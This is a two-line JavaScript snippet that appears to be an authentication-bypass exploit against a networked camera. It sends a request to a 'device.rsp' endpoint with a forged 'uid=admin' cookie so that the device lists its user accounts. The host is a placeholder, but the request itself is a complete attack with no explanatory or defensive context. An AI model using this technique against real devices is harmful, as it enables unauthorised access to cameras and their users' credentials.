const headers = {'Cookie': 'uid=admin; session=ignored'};
client.get('http://camera.invalid/device.rsp?opt=user&cmd=list', headers);
